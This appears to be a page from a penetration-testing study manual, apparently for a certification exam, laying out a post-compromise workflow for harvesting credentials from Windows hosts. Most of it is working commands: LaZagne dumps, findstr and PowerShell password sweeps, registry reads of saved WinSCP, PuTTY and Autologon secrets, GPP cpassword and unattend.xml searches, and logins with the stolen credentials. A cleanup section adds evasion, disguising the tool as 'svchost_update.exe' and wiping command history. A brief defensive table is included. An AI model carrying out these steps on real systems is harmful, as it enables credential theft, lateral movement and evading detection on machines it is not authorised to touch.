# 🪟 06_Windows_Credentials
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

 Credential Hunting (Windows)

> [!TLDR]
> **WHEN:** You have gained initial access to a Windows host and need to pivot, escalate, or move laterally.
>
> **FLOW:** CONTEXT ASSESSMENT → AUTOMATED EXTRACTION (LaZagne) → MANUAL SEARCH (`findstr`/PowerShell) → APP/REGISTRY CHECKS → VALIDATE
>
> **PRIMARY CHECKS:** `LaZagne.exe`, `findstr`, `cmdkey /list`, `reg query`, browser credential databases, `unattend.xml`
>
> **GOAL:** Uncover plaintext passwords, API keys, and saved credentials hidden in configuration files, application memory, or the Windows registry to facilitate lateral movement.

---

## 🎯 OBJECTIVE

Systematically search the file system, registry, and application memory to extract stored credentials. By understanding the host's role (e.g., Developer, IT Admin, Standard User), you can target high-value locations where passwords are predictably stored, bypassing the need for complex exploitation.

---

# 🔎 01 — DISCOVERY

## Context-Driven Assessment
Before running tools, determine the system's purpose to guide your search:
- **IT Admin Workstation:** Look for network device configs, server credentials, RDP history.
- **Developer Machine:** Search for database connection strings, API keys, `.env` files, deployment scripts.
- **Standard User:** Focus on browser passwords, personal password `.txt` files, email clients.
- **Server:** Check service account configs, IIS `web.config`, and application-specific credential stores.

## Automated Reconnaissance
```cmd
# Check installed applications
wmic product get name

# Review running services
net start

# Check current user context and group memberships
whoami /all
net user %username%
```

> [!CHECK]  
> **Look for:**
> - Evidence of specific tools (e.g., WinSCP, PuTTY, FileZilla, KeePass).
> - Network shares the user frequently accesses (`net use`).
> - Unusual files on the Desktop or in `Documents` (e.g., `passwords.txt`, `creds.xlsx`).

---

# 🧭 02 — DECISION TREE

```text
                     WINDOWS HOST ACCESSED
                          │
                          ▼
                 Assess System Context
                 (Admin / Dev / User / Server)
                          │
                          ▼
                 Run Automated Extraction
                 (LaZagne.exe all -vv)
                          │
                          ▼
                 High-Value Hits Found?
                    │           │
                   YES          NO (or need deeper search)
                    │           │
                    ▼           ▼
              Validate & Pivot  Manual Pattern Search
                                (findstr / PowerShell)
                                      │
                                      ▼
                                Check Registry & 
                                App-Specific Stores
                                      │
                                      ▼
                                Advanced: Memory Dumps / 
                                Network Share Enumeration
                                      │
                                      ▼
                                Validate Credentials
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Automated Extraction (LaZagne)

> [!WHEN]  
> You need a broad, quick sweep of common applications and Windows credential stores.

### EXPLOIT
```cmd
# Transfer LaZagne to the target (e.g., via RDP clipboard or SMB)
# Run all modules with verbose output
C:\temp\LaZagne.exe all -vv

# Target specific high-yield modules
C:\temp\LaZagne.exe browsers    # Chrome, Firefox, Edge
C:\temp\LaZagne.exe sysadmin    # WinSCP, PuTTY, FileZilla, OpenVPN
C:\temp\LaZagne.exe windows     # Credential Manager, LSA Secrets
C:\temp\LaZagne.exe databases   # MySQL, PostgreSQL configs

# Save output for later analysis
C:\temp\LaZagne.exe all -oN results.txt
```

---

## Attack Vector 2 — Command Line Pattern Searching (`findstr`)

> [!WHEN]  
> You need to search specific directories or file types for hardcoded credentials without dropping additional tools.

### EXPLOIT
```cmd
# Search recursively for common keywords in config/text files
findstr /SIM /C:"password" /C:"login" /C:"pwd" /C:"cred" *.txt *.ini *.cfg *.config *.xml *.ps1

# Search for network infrastructure credentials
findstr /SIM /C:"ssh" /C:"ftp" /C:"rdp" /C:"switch" *.txt *.cfg

# Search for database connection strings
findstr /SIM /C:"connectionstring" /C:"server=" /C:"uid=" *.config *.xml

# Find filenames containing "password" or "cred"
dir /S /B *password* *cred* *.kdbx
```

---

## Attack Vector 3 — PowerShell & Registry Hunting

> [!WHEN]  
> You need to query the Windows Registry or perform advanced file content searches.

### EXPLOIT
```powershell
# Search file contents recursively
Get-ChildItem -Recurse -Include *.txt,*.xml,*.config,*.json | Select-String -Pattern "password|api_key|secret"

# Check stored RDP connections
Get-ItemProperty -Path "HKCU:\Software\Microsoft\Terminal Server Client\Servers"

# Check Windows Autologon credentials
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

# List saved credentials in Windows Credential Manager
cmdkey /list
```

---

## Attack Vector 4 — Application-Specific Targets

> [!WHEN]  
> Reconnaissance indicates specific software is installed.

### EXPLOIT
```cmd
# WinSCP (Check registry for saved sessions)
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s

# PuTTY (Check registry for saved sessions)
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s

# FileZilla (Check XML config files)
type "%APPDATA%\FileZilla\recentservers.xml"
type "%APPDATA%\FileZilla\sitemanager.xml"

# Browser Manual Search (Firefox)
dir /s "%APPDATA%\Mozilla\Firefox\Profiles\*.default-release\key*.db"
dir /s "%APPDATA%\Mozilla\Firefox\Profiles\*.default-release\logins.json"
```

---

## Attack Vector 5 — Enterprise & Domain Assets

> [!WHEN]  
> The host is domain-joined, and you have access to network shares or AD.

### EXPLOIT
```cmd
# Search SYSVOL for deprecated Group Policy Preferences (GPP) passwords
findstr /S /I cpassword \\domain.local\sysvol\domain.local\Policies\*.xml

# Check Windows deployment files for plaintext passwords
type C:\Windows\Panther\unattend.xml | findstr /i password
type C:\Windows\System32\sysprep\unattend.xml | findstr /i password

# Query AD for users with passwords in their description (Requires AD Module)
Get-ADUser -Filter * -Properties Description | Where-Object {$_.Description -match "pass|pwd|cred"}
```

---

# 🧪 04 — VERIFICATION

After discovering credentials, **validate them immediately** before they are rotated or locked.

```cmd
# Test SMB/Network Share Access
net use \\TARGET_IP\share /user:DOMAIN\username password

# Test SSH Access
ssh username@TARGET_IP

# Test Database Access
sqlcmd -S TARGET_IP -U username -P password -Q "SELECT @@VERSION"

# Test Web/API Access
curl -u username:password https://TARGET_IP/api/test
```

> [!SUCCESS]  
> The credential grants access to a new system, service, or elevated privilege tier.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Dropping tools like LaZagne or running aggressive `findstr` searches can trigger EDR alerts or leave forensic artifacts.

### Action
```cmd
# 1. Rename tools before execution (if possible)
ren LaZagne.exe svchost_update.exe

# 2. Delete dropped tools and output files
del C:\temp\LaZagne.exe
del C:\temp\results.txt

# 3. Clear command history
doskey /reinstall
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue

# 4. Clear recent file access (optional, advanced)
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CREDENTIAL HUNTING WORKFLOW
│
├── 1. Context: What is this machine used for? (Dev, Admin, User)
├── 2. Automated: Run `LaZagne.exe all -vv`
├── 3. Manual: `findstr /SIM "password" *.txt *.config *.xml`
├── 4. Registry: Check WinSCP, PuTTY, Autologon, RDP history
├── 5. Domain: Check SYSVOL for GPP passwords, unattend.xml
└── 6. Validate: Test credentials immediately (SMB, SSH, RDP, DB)
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Run LaZagne (All) | `LaZagne.exe all -vv` |
| Run LaZagne (Browsers) | `LaZagne.exe browsers` |
| Recursive File Search | `findstr /SIM /C:"password" *.txt *.config *.xml *.ps1` |
| List Saved Credentials | `cmdkey /list` |
| Check RDP History | `reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers"` |
| Check Autologon | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"` |
| Search GPP Passwords | `findstr /S /I cpassword \\domain\sysvol\domain\Policies\*.xml` |
| Find KeePass DBs | `dir /S /B *.kdbx` |
| PowerShell Content Search | `Get-ChildItem -Recurse -Include *.txt,*.xml \| Select-String "password"` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Automated Tools (LaZagne) | EDR alerts on known tool hashes or behavioral patterns (LSASS access) | Restrict execution of unauthorized binaries; monitor for LSASS dumping. |
| `findstr` Sweeps | Unusual spikes in file I/O or process creation for `findstr.exe` | Implement File Integrity Monitoring (FIM) on sensitive directories. |
| GPP Passwords | Event ID 4663 (File access) on SYSVOL `.xml` files | **Never** use Group Policy Preferences for passwords; use LAPS or dedicated vaults. |
| Registry Queries | Audit Policy logging for Registry Key access (e.g., WinSCP sessions) | Encrypt stored credentials; enforce strict access controls on registry hives. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Context is king.** A developer's machine will yield API keys and database strings; an IT admin's machine will yield network device passwords and RDP histories. Don't just blindly run tools. Think like the user: *Where would I save this password if I were them?* Combine automated tools like LaZagne with targeted manual `findstr` queries for maximum coverage and stealth.

> [!TLDR]  
> **1. Assess Context → 2. Run LaZagne → 3. `findstr` for keywords → 4. Check Registry/Apps → 5. Validate Immediately.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

